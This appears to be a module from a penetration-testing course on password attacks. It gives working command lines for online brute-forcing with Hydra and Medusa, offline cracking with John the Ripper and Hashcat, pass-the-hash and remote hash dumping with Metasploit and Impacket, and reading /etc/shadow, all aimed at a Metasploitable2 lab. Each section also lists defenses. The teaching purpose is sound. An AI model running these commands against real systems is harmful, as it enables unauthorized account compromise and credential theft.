# 06 — Password Attacks

Passwords are the most common authentication mechanism and also the most commonly broken. This module covers online attacks (against live services), offline attacks (against captured hashes), and pass-the-hash techniques.

---

## OSI Layer Context

| Layer | Relevance |
|-------|-----------|
| **L7 Application** | Online brute-force against HTTP, SSH, FTP, SMTP, RDP, etc. |
| **L6 Presentation** | Hash types, encoding — MD5, SHA, NTLM, bcrypt |
| **L5 Session** | Session tokens from stolen cookies as password equivalents |
| **L4 Transport** | TCP connections during online attacks |
| **L3 Network** | IP-based rate limiting and geo-blocks |
| **L2 Data Link** | LAN capture of challenge-response hashes (NTLMv2, NetNTLM) |
| **L1 Physical** | Physical access for offline hash extraction |

---

## Logical Order

```
1. Determine attack type:
   a. Online — target is live (SSH, HTTP login, FTP...)
   b. Offline — you have a hash file (from DB dump, SAM, /etc/shadow)
2. Identify the hash type (hashid, hash-identifier)
3. Online: use Hydra or Medusa
4. Offline: use John the Ripper or Hashcat
5. Pass-the-Hash: use captured NTLM hash directly (Windows)
6. Credential stuffing: use leaked creds list
7. Document cracked credentials and affected accounts
```

---

## Tools

### Hydra — Online Brute-Force

```bash
# SSH brute-force
hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://192.168.56.102
hydra -L users.txt -P /usr/share/wordlists/rockyou.txt ssh://192.168.56.102 -t 4

# FTP
hydra -l ftp -P /usr/share/wordlists/rockyou.txt ftp://192.168.56.102

# HTTP POST form
hydra -l admin -P /usr/share/wordlists/rockyou.txt 192.168.56.102 \
  http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed"

# HTTP GET Basic Auth
hydra -l admin -P /usr/share/wordlists/rockyou.txt http-get://192.168.56.102/protected/

# RDP
hydra -l administrator -P /usr/share/wordlists/rockyou.txt rdp://192.168.56.102

# SMTP
hydra -l user@example.com -P /usr/share/wordlists/rockyou.txt smtp://mail.example.com

# POP3
hydra -l user -P /usr/share/wordlists/rockyou.txt pop3://192.168.56.102

# IMAP
hydra -l user -P /usr/share/wordlists/rockyou.txt imap://192.168.56.102

# SMB
hydra -l administrator -P /usr/share/wordlists/rockyou.txt smb://192.168.56.102

# MySQL (also in module 05)
hydra -l root -P /usr/share/wordlists/rockyou.txt mysql://192.168.56.102

# Resume interrupted session
hydra -R

# Verbose mode
hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://192.168.56.102 -V

# Save results
hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://192.168.56.102 -o /tmp/hydra_results.txt
```

**OSI Layer:** L7, L4  
**Weakness exposed:** Weak passwords on network services  
**Defense:** Account lockout (5 attempts); fail2ban; MFA; certificate-based SSH auth

---

### Medusa — Parallel Online Brute-Force

```bash
# SSH
medusa -h 192.168.56.102 -u root -P /usr/share/wordlists/rockyou.txt -M ssh

# FTP
medusa -h 192.168.56.102 -u ftp -P /usr/share/wordlists/rockyou.txt -M ftp

# HTTP Basic Auth
medusa -h 192.168.56.102 -u admin -P /usr/share/wordlists/rockyou.txt -M http -m AUTH:BASIC

# HTTP Form
medusa -h 192.168.56.102 -u admin -P /usr/share/wordlists/rockyou.txt \
  -M web-form -m "FORM:/login.php:username=&password=:invalid"

# Multiple hosts
medusa -H hosts.txt -u admin -P /tmp/pass.txt -M ssh -t 10

# Telnet
medusa -h 192.168.56.102 -u root -P /usr/share/wordlists/rockyou.txt -M telnet
```

**OSI Layer:** L7  
**Weakness exposed:** Weak/default passwords  
**Defense:** Fail2ban; tarpit slow IPs; honeypots

---

### John the Ripper — Offline Password Cracking

```bash
# Identify hash format
hash-identifier
# Or:
hashid '$1$abcdef$XYZ...'

# Crack /etc/shadow
sudo unshadow /etc/passwd /etc/shadow > /tmp/combined.txt
john /tmp/combined.txt

# Crack with wordlist
john --wordlist=/usr/share/wordlists/rockyou.txt /tmp/combined.txt

# Crack with rules (mangling)
john --wordlist=/usr/share/wordlists/rockyou.txt --rules /tmp/combined.txt

# Show cracked passwords
john --show /tmp/combined.txt

# Specific format
john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
john --format=NT --wordlist=/usr/share/wordlists/rockyou.txt ntlm_hashes.txt
john --format=bcrypt --wordlist=/usr/share/wordlists/rockyou.txt bcrypt_hashes.txt

# Crack a zip password
zip2john protected.zip > zip_hash.txt
john zip_hash.txt --wordlist=/usr/share/wordlists/rockyou.txt

# Crack PDF
pdf2john protected.pdf > pdf_hash.txt
john pdf_hash.txt --wordlist=/usr/share/wordlists/rockyou.txt

# Crack SSH private key passphrase
ssh2john id_rsa > id_rsa_hash.txt
john id_rsa_hash.txt --wordlist=/usr/share/wordlists/rockyou.txt

# Crack NTDS.dit (Active Directory)
# After extracting with secretsdump:
john --format=NT --wordlist=/usr/share/wordlists/rockyou.txt ntds_hashes.txt
```

**OSI Layer:** L6 (hash format), L7 (source)  
**Weakness exposed:** Weak, reused, or dictionary-based passwords  
**Defense:** bcrypt/Argon2 with cost factor ≥12; enforce complexity + length ≥14 chars

---

### Hashcat — GPU-Accelerated Cracking

```bash
# Attack modes:
# 0=dictionary, 1=combination, 3=brute-force mask, 6=dict+mask, 7=mask+dict

# MD5 dictionary attack
hashcat -m 0 -a 0 hashes.txt /usr/share/wordlists/rockyou.txt

# NTLM (Windows)
hashcat -m 1000 -a 0 ntlm_hashes.txt /usr/share/wordlists/rockyou.txt

# SHA-256
hashcat -m 1400 -a 0 sha256_hashes.txt /usr/share/wordlists/rockyou.txt

# bcrypt
hashcat -m 3200 -a 0 bcrypt_hashes.txt /usr/share/wordlists/rockyou.txt

# WPA2 (from wireless capture)
hashcat -m 2500 -a 0 capture.hccapx /usr/share/wordlists/rockyou.txt

# Brute-force mask (8 chars: uppercase + digits)
hashcat -m 0 -a 3 hashes.txt ?u?u?u?u?d?d?d?d

# Rules-based attack
hashcat -m 0 -a 0 hashes.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# Show cracked
hashcat -m 0 hashes.txt --show

# Check GPU status
hashcat -b    # benchmark
```

**OSI Layer:** L6  
**Weakness exposed:** Any weak hash — MD5, NTLM, SHA1 are trivial with GPU  
**Defense:** Argon2id; bcrypt; PBKDF2 with 600,000+ iterations; long unique passwords

---

### Pass-the-Hash — Windows NTLM

```bash
# Extract hashes from local SAM (requires SYSTEM access)
# Via Metasploit:
msfconsole
use post/windows/gather/hashdump
# Or secretsdump.py

# Pass-the-Hash with PSexec (Metasploit)
use exploit/windows/smb/psexec
set RHOSTS 192.168.56.102
set SMBUser administrator
set SMBPass aad3b435b51404eeaad3b435b51404ee:8846f7eaee8fb117ad06bdd830b7586c
run

# Impacket psexec
python3 /usr/share/doc/python3-impacket/examples/psexec.py \
  -hashes aad3b435b51404eeaad3b435b51404ee:8846f7eaee8fb117ad06bdd830b7586c \
  administrator@192.168.56.102

# Impacket secretsdump — dump all hashes remotely
python3 /usr/share/doc/python3-impacket/examples/secretsdump.py \
  administrator:password@192.168.56.102
```

**OSI Layer:** L7 (SMB), L4 (TCP 445)  
**Weakness exposed:** PtH bypasses password knowledge entirely  
**Defense:** LAPS (Local Admin Password Solution); disable LM hashes; Credential Guard; restricted admin mode

---

### CeWL — Custom Wordlist from Website

```bash
# Crawl target site and generate wordlist
cewl http://target.com -d 3 -m 5 -w /tmp/custom_wordlist.txt

# Include emails
cewl http://target.com -e -w /tmp/custom_wordlist.txt

# With authentication
cewl http://target.com --auth_type basic --auth_user admin --auth_pass password
```

**OSI Layer:** L7  
**Weakness exposed:** Employees often use company-related words as passwords  
**Defense:** Password managers; prohibit dictionary words even custom ones

---

## Hands-On Lab Scenario

**Target:** Metasploitable2 at 192.168.56.102

```bash
# Step 1 — Online SSH brute-force
hydra -l msfadmin -P /usr/share/wordlists/rockyou.txt ssh://192.168.56.102 -t 4 -V

# Step 2 — FTP brute-force
hydra -l ftp -P /usr/share/wordlists/rockyou.txt ftp://192.168.56.102

# Step 3 — HTTP form brute-force (DVWA)
hydra -l admin -P /usr/share/wordlists/rockyou.txt 192.168.56.102 \
  http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed"

# Step 4 — Grab /etc/shadow after gaining SSH
ssh msfadmin@192.168.56.102
sudo cat /etc/shadow > /tmp/shadow_hashes.txt
# Transfer to Kali
scp msfadmin@192.168.56.102:/tmp/shadow_hashes.txt /tmp/

# Step 5 — Crack offline with John
unshadow /etc/passwd shadow_hashes.txt > combined.txt  # if you have passwd too
john --wordlist=/usr/share/wordlists/rockyou.txt combined.txt
john --show combined.txt

# Step 6 — Hashcat on MD5 hashes from DVWA DB
hashcat -m 0 dvwa_hashes.txt /usr/share/wordlists/rockyou.txt --show
```

---

## Security Weaknesses Summary

| Weakness | Impact | Mitigation |
|----------|--------|-----------|
| No account lockout | Unlimited brute-force | 5-attempt lockout; MFA |
| Short/simple passwords | Cracked in seconds | Minimum 14 chars; passphrase policy |
| MD5/SHA1/NTLM hashes | GPU cracks in minutes/hours | bcrypt/Argon2; salted hashes |
| Password reuse | One breach = all accounts compromised | Password manager; unique passwords |
| No MFA | Single-factor failure | Enforce MFA on all remote access |
| Pass-the-Hash (Windows) | No password needed after compromise | Credential Guard; LAPS; tier model |
| Default service passwords | Immediate compromise | Change all defaults at deployment |
